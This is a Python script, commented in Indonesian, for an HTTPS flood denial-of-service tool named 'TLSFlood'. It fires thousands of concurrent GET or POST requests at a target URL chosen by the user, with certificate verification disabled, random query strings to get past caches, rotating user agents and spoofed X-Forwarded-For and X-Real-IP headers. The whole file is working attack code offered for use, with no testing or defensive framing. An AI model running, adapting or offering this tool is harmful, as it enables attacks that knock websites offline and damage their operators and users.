#!/usr/bin/env python3
import asyncio
import ssl
import random
import time
import argparse
import sys
from concurrent.futures import ThreadPoolExecutor

try:
    import aiohttp
    from aiohttp import ClientSession, TCPConnector, ClientTimeout
except ImportError:
    print("Install aiohttp: pip install aiohttp")
    sys.exit(1)

# konfigurasi
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
]

def random_string(n=8):
    return ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=n))

def random_ip():
    return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,255)}"

class TLSFlood:
    def __init__(self, url, tasks=1000, duration=60, method='GET', post_data=None, headers=None):
        self.url = url
        self.tasks = tasks
        self.duration = duration
        self.method = method.upper()
        self.post_data = post_data
        self.custom_headers = headers or {}
        self.request_count = 0
        self.start_time = None
        self.ssl_context = ssl.create_default_context()
        self.ssl_context.check_hostname = False
        self.ssl_context.verify_mode = ssl.CERT_NONE

    async def attack_worker(self, session, stop_event):
        while not stop_event.is_set():
            try:
                # random query parameter untuk bypass cache
                url = self.url
                if '?' in url:
                    url += f"&_r={random_string(6)}&_t={int(time.time()*1000)}"
                else:
                    url += f"?_r={random_string(6)}&_t={int(time.time()*1000)}"

                headers = {
                    'User-Agent': random.choice(USER_AGENTS),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Connection': 'keep-alive',
                    'Upgrade-Insecure-Requests': '1',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache',
                    'X-Forwarded-For': random_ip(),
                    'X-Real-IP': random_ip(),
                }
                headers.update(self.custom_headers)

                if self.method == 'POST':
                    data = self.post_data if self.post_data else f"key={random_string(10)}&val={random_string(10)}"
                    async with session.post(url, headers=headers, data=data, ssl=self.ssl_context, timeout=ClientTimeout(total=5)) as resp:
                        await resp.read()
                else:
                    async with session.get(url, headers=headers, ssl=self.ssl_context, timeout=ClientTimeout(total=5)) as resp:
                        await resp.read()
                self.request_count += 1
            except:
                pass

    async def run(self):
        connector = TCPConnector(limit=0, limit_per_host=0, ttl_dns_cache=300, use_dns_cache=True, enable_cleanup_closed=True)
        async with ClientSession(connector=connector) as session:
            stop_event = asyncio.Event()
            workers = [asyncio.create_task(self.attack_worker(session, stop_event)) for _ in range(self.tasks)]
            self.start_time = time.time()
            await asyncio.sleep(self.duration)
            stop_event.set()
            await asyncio.gather(*workers, return_exceptions=True)
            elapsed = time.time() - self.start_time
            print(f"\nTotal requests: {self.request_count}, Avg RPS: {self.request_count/elapsed:.0f}")

def main():
    parser = argparse.ArgumentParser(description='TLS/HTTPS Flood Tool')
    parser.add_argument('-u', '--url', required=True, help='Target URL (https://...)')
    parser.add_argument('-t', '--tasks', type=int, default=2000, help='Number of concurrent tasks (default: 2000)')
    parser.add_argument('-d', '--duration', type=int, default=60, help='Duration in seconds (default: 60)')
    parser.add_argument('-m', '--method', default='GET', choices=['GET', 'POST'], help='HTTP method')
    parser.add_argument('-p', '--post-data', help='POST data (string)')
    parser.add_argument('-H', '--header', action='append', help='Custom headers (format: "Name: value")')
    args = parser.parse_args()

    if not args.url.startswith('https://'):
        print("Warning: For TLS flood, use HTTPS URL. Continuing anyway.")
    
    headers = {}
    if args.header:
        for h in args.header:
            if ':' in h:
                key, val = h.split(':', 1)
                headers[key.strip()] = val.strip()
    
    flood = TLSFlood(args.url, args.tasks, args.duration, args.method, args.post_data, headers)
    print(f"Starting {args.method} flood on {args.url}")
    print(f"Concurrent tasks: {args.tasks}, Duration: {args.duration}s")
    asyncio.run(flood.run())

if __name__ == '__main__':
    main()